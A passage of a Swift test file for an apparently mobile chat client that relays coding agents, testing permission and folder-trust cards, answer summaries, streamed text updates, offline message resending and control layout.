            ChatAsk.line(trust("yes"), said: nil, me: "x", device: "iPhone") == String(localized: "Trusted \("orbit")")
                + " · MacBook")
        #expect(
            ChatAsk.line(trust("no"), said: nil, me: "x", device: "iPhone") == String(
                localized: "Not trusted: \("orbit")") + " · MacBook")
    }

    /// Of a project with several repositories one card asks about them all:
    /// each folder is there whole, and the line it leaves names every one.
    @Test func theQuestionOfTrustNamesEachOfSeveralFolders() {
        func trust(_ fields: [String: Any], answered choice: String = "no") -> ChatItem {
            item(
                [
                    "id": "t", "kind": "ask", "of": "allow", "trust": true, "title": "Do you trust these folders?",
                    "choices": [
                        ["id": "yes", "name": "Trust and Go On", "main": true],
                        ["id": "no", "name": "Don’t Trust", "no": true],
                    ],
                    "answer": ["by": "MacBook", "choice": choice], "state": "answered",
                ].merging(fields) { $1 })
        }
        let folders = ["/Users/ada/Developer/acme/web", "/Users/ada/Developer/acme/server"]
        let several: [String: Any] = ["folders": folders, "what": folders.joined(separator: ", ")]
        #expect(ChatAsk.folders(trust(several)) == folders)
        let both = String(localized: "\("web") and \("server")")
        #expect(
            ChatAsk.line(trust(several), said: nil, me: "x", device: "iPhone") == String(
                localized: "Not trusted: \(both)") + " · MacBook")
        #expect(
            ChatAsk.line(trust(several, answered: "yes"), said: nil, me: "x", device: "iPhone") == String(
                localized: "trusted.folders %@", defaultValue: "Trusted \(both)") + " · MacBook")
        // One folder is what the card is about, as ever; no other card names any.
        #expect(ChatAsk.folders(trust(["what": folders[0]])) == [folders[0]])
        #expect(ChatAsk.folders(trust(["what": folders[0], "folders": [folders[0]]])) == [folders[0]])
        #expect(ChatAsk.folders(trust(several.merging(["trust": false]) { $1 })).isEmpty)
    }

    @Test func anAskWithoutATurnIsDrawnAndItsLineStays() {
        // A request from work in the background has no turn: an ordinary approval.
        let open = item([
            "id": "b", "kind": "ask", "at": 1, "of": "allow", "title": "Run this command?", "code": "make",
            "state": "open",
        ])
        // Open, it is a row that draws nothing: its card comes from the state's asks, turn or none.
        #expect(ids(ChatFeed.rows([open], state: nil, opened: [])) == ["b"])
        let answered = item([
            "id": "b", "kind": "ask", "at": 1, "of": "allow", "title": "Run this command?", "code": "make",
            "answer": ["by": "x", "choice": "allow"], "state": "answered",
        ])
        #expect(ids(ChatFeed.rows([answered], state: nil, opened: [])) == ["b"])
    }

    @Test func aChatIsStartedByItsAgentsChatName() {
        #expect(StartOrder.program("claude", chat: true) == "chat:claude")
        // Antigravity's program is agy; a chat knows it as antigravity.
        #expect(StartOrder.program("agy", chat: true) == "chat:antigravity")
        #expect(StartOrder.program("claude", chat: false) == "claude")
        // A Terminal stays a Terminal.
        #expect(StartOrder.program("", chat: true) == "")
    }

    @Test func theEndOfACutCommandIsNotTheEndOfTheWhole() {
        // The end of the beginning was seen; then the whole arrives: Allow shows its end first.
        var known = ChatAllowState()
        known.seenEnd = true
        #expect(ChatAsk.press(cut: true, whole: known.whole, seenEnd: known.seenEnd) == .fetch)
        known.failed = true
        known.fetched()
        #expect(ChatAsk.press(cut: true, whole: known.whole, seenEnd: known.seenEnd) == .show)
        #expect(!known.failed)
    }

    @Test func hiddenLinesAreLinesOfTheCommandBelowTheView() {
        // Nothing measured yet: all of it is out of sight.
        #expect(ChatAsk.hidden(lines: 40, shown: []) == 40)
        #expect(ChatAsk.hidden(lines: 40, shown: ["title", "line-0", "line-5"]) == 34)
        #expect(ChatAsk.hidden(lines: 40, shown: ["line-39", "after-why"]) == 0)
        #expect(ChatAsk.hidden(lines: 0, shown: ["title"]) == 0)
    }

    @Test func anAnsweredCardLeavesTheDesktopsLine() {
        let choices: [[String: Any]] = [
            ["id": "allow", "name": "Allow", "main": true],
            ["id": "always", "name": "Always allow cargo", "standing": true],
            ["id": "deny", "name": "Don’t Allow", "no": true],
        ]
        func allow(_ choice: String, by: String) -> ChatItem {
            item([
                "id": "a", "kind": "ask", "of": "allow", "title": "Run this command?", "code": "cargo check\n--all",
                "choices": choices, "answer": ["by": by, "choice": choice], "state": "answered",
            ])
        }
        #expect(
            ChatAsk.line(allow("allow", by: "MacBook"), said: nil, me: "Ada's iPhone", device: "iPhone")
                == String(localized: "Allowed") + " cargo check · MacBook")
        #expect(
            ChatAsk.line(allow("deny", by: "Ada's iPhone"), said: nil, me: "Ada's iPhone", device: "iPhone")
                == String(localized: "Not allowed") + ": cargo check · " + String(localized: "you, on the iPhone"))
        #expect(
            ChatAsk.line(allow("always", by: "MacBook"), said: nil, me: "x", device: "iPhone")
                == ChatWords.local("Always allow cargo") + " · MacBook")
        #expect(
            ["allow", "always", "deny"].map { ChatAsk.sign(allow($0, by: "MacBook")) }
                == ["checkmark.circle", "checkmark.circle", "xmark.circle"])
        // A plan's names nothing that could stand after a colon.
        let plan = item([
            "id": "p", "kind": "ask", "of": "allow", "plan": "t1", "title": "Start on this plan?", "state": "answered",
            "choices": [["id": "deny", "name": "Keep Planning", "no": true]],
            "answer": ["by": "MacBook", "choice": "deny", "words": "Line 4\n> - Four\nTwo."],
        ])
        #expect(
            ChatAsk.line(plan, said: nil, me: "x", device: "iPhone") == ChatWords.local("Keep Planning") + " · MacBook")
        // This device's answer came second: the line says whose counted.
        #expect(
            ChatAsk.line(allow("allow", by: "MacBook"), said: "MacBook answered it already.", me: "x", device: "iPhone")
                == String(localized: "Allowed") + " cargo check · MacBook answered it already.")
        let question = item([
            "id": "q", "kind": "ask", "of": "choose", "state": "answered",
            "questions": [["id": "a", "title": "?", "choices": [["id": "keep", "name": "Keep its last frame"]]]],
            "answer": ["by": "x", "answers": ["a": ["keep", "own words"]]],
        ])
        #expect(
            ChatAsk.line(question, said: nil, me: "x", device: "iPad")
                == "? Keep its last frame, own words · " + String(localized: "you, on the iPad"))
        #expect(
            ChatAsk.given(question, said: nil, me: "y", device: "iPhone")
                == [
                    ChatAsk.Given(
                        question: "?",
                        answers: [.init(words: "Keep its last frame", marked: true), .init(words: "own words")], who: "x")
                ])
        // Passed over, or answered in the Terminal, where what comes later.
        let passed = item([
            "id": "q", "kind": "ask", "of": "choose", "state": "answered", "questions": [["id": "q1", "title": "Tea?"]],
            "answer": ["by": "Terminal", "answers": ["q1": [String]()]],
        ])
        #expect(
            ChatAsk.given(passed, said: nil, me: "x", device: "iPhone")[0].answers
                == [.init(words: String(localized: "Skipped"))])
        #expect(ChatAsk.decided(passed))
        let there = item([
            "id": "q", "kind": "ask", "of": "choose", "state": "answered", "questions": [["id": "q1", "title": "Tea?"]],
            "answer": ["by": "Terminal"],
        ])
        #expect(
            ChatAsk.given(there, said: nil, me: "x", device: "iPhone")[0].answers
                == [.init(words: String(localized: "Answered"))])
        #expect(!ChatAsk.decided(there))
        let gone = item(["id": "g", "kind": "ask", "of": "allow", "title": "Run this command?", "state": "gone"])
        #expect(
            ChatAsk.line(gone, said: nil, me: "x", device: "iPhone") == ChatWords.local("Run this command?") + " "
                + String(localized: "(withdrawn)"))
    }

    /// Words that come to what is said or printed now are taken by their row alone: nobody who
    /// draws by the conversation is told, many times a second.
    @Test func wordsThatComeAreTakenByTheirRowAlone() throws {
        let feed = ChatFeed(terminal: TerminalID(44))
        func say(_ json: String) throws {
            feed.session.apply(try JSONDecoder().decode([String: ChatValue].self, from: Data(json.utf8)))
        }
        func rows() -> [ChatFeed.Row] { ChatFeed.rows(feed.items, state: feed.state, opened: []) }
        try say(#"{"hello":1,"epoch":"e","chat":"c"}"#)
        try say(
            #"{"n":1,"set":[{"id":"u","kind":"user","at":1,"text":"Go"},{"id":"t","kind":"turn","at":2,"began":1},"#
                + #"{"id":"a","kind":"text","at":3,"turn":"t","text":"One","open":true}],"state":{"phase":"working"}}"#)
        try say(#"{"ready":true}"#)
        nonisolated(unsafe) var isTold = false
        withObservationTracking { _ = feed.items } onChange: { isTold = true }
        let row = try #require(rows().first { $0.id == "a" })
        #expect(row.grown(feed.item) == nil)
        try say(#"{"n":2,"grow":{"id":"a","from":3,"text":" two"}}"#)
        #expect(!isTold && feed.grown == 1 && feed.items.last?.text == "One two")
        guard case .text(let now, _)? = row.grown(feed.item) else {
            Issue.record("the row has no more words")
            return
        }
        #expect(now.text == "One two" && rows().first { $0.id == "a" } == row.grown(feed.item))
        // A new one is told to all, and so are its first words.
        try say(#"{"n":3,"set":[{"id":"b","kind":"text","at":4,"turn":"t","text":"","open":true}]}"#)
        #expect(isTold)
        isTold = false
        withObservationTracking { _ = feed.items } onChange: { isTold = true }
        try say(#"{"n":4,"grow":{"id":"b","from":0,"text":"Three"}}"#)
        #expect(isTold && feed.items.last?.text == "Three")
    }

    @Test func onlyAFollowedConversationIsOverOnceTheComputerHasNone() {
        // A chat of its own comes back, as after an update.
        let own = ChatFeed(terminal: TerminalID(41))
        for _ in 0..<3 { own.session.onFailure?(ChatFailure.none) }
        #expect(!own.gone && own.problem == nil)
        // Named still: what shows it may only be starting, and is asked again a few times.
        let named = ChatFeed(terminal: TerminalID(42))
        named.followed = { true }
        named.session.onFailure?(ChatFailure.none)
        named.session.onFailure?(BridgeFailure.ended)
        for _ in 0..<4 { named.session.onFailure?(ChatFailure.none) }
        #expect(!named.gone)
        named.session.onFailure?(ChatFailure.none)
        #expect(named.gone)
        // Its line ended and the computer names none: over at once.
        let left = ChatFeed(terminal: TerminalID(43))
        left.followed = { false }
        left.session.onFailure?(BridgeFailure.ended)
        #expect(left.gone)
    }

    /// "What you write without a connection waits on the phone and is sent
    /// once", on the phone's side: kept with its key while nothing answers,
    /// and after the app started again shown and given once more with that
    /// key, once however often the chat appears. (The chat taking a key once
    /// is ChatWithAnAgentOverABridge's.)
    @Test func aMessageWrittenOfflineIsKeptAndGoesAgainWithItsKey() async throws {
        let chat = "offline-test-" + UUID().uuidString
        defer { ChatOutbox.save([], chat) }
        let before = ChatFeed(terminal: TerminalID(41))
        before.send("Written offline", after: false, chat: chat)
        let kept = ChatOutbox.entries(chat)
        #expect(kept.map(\.text) == ["Written offline"])
        #expect(before.outbox == kept)
        // The request waits for the stream with the kept key.
        try await waitFor { before.session.waiting == kept.map(\.key) }

        // The app closed and started again: a new feed for the same chat.
        let after = ChatFeed(terminal: TerminalID(41))
        #expect(after.outbox.isEmpty && after.session.waiting.isEmpty)
        after.resume(chat: chat)
        after.resume(chat: chat)
        #expect(after.outbox == kept)
        try await waitFor { after.session.waiting == kept.map(\.key) }
        try await Task.sleep(for: .milliseconds(50))
        #expect(after.session.waiting == kept.map(\.key))
    }

    private func waitFor(_ condition: () -> Bool) async throws {
        _ = try await comes { condition() }
        #expect(condition())
    }

    @Test func languagesOverCodeAreNamed() {
        #expect(ChatCode.name("rs") == "Rust" && ChatCode.name("ts") == "TypeScript" && ChatCode.name("sh") == "Shell")
        #expect(ChatCode.name("zig") == "zig")
    }
}

/// Finds the tests' bundle, which carries Android's table of the engine's words.
private final class EngineWordsMarker {}

struct ChatFieldRowTests {
    /// Words that would wrap beside the controls take the whole width; on a
    /// Duo only when that costs no height.
    @Test func theControlsGoUnderWordsThatWouldWrap() {
        func under(_ beside: CGFloat, _ across: CGFloat, sparing: Bool) -> Bool {
            ChatFieldRow.goesUnder(
                beside: beside, across: across, under: min(across, 132) - 8 + 44, most: 132, sparing: sparing)
        }
        // One line stays beside them, and so does a line that ends in a return at either width.
        #expect(!under(44, 44, sparing: false) && !under(66, 66, sparing: false))
        #expect(under(66, 44, sparing: false) && under(110, 66, sparing: false))
        #expect(!under(66, 44, sparing: true) && under(110, 66, sparing: true))
        // Nor beside them when not all the words are in sight there.
        #expect(!under(132, 110, sparing: true) && under(154, 110, sparing: true))
    }
}
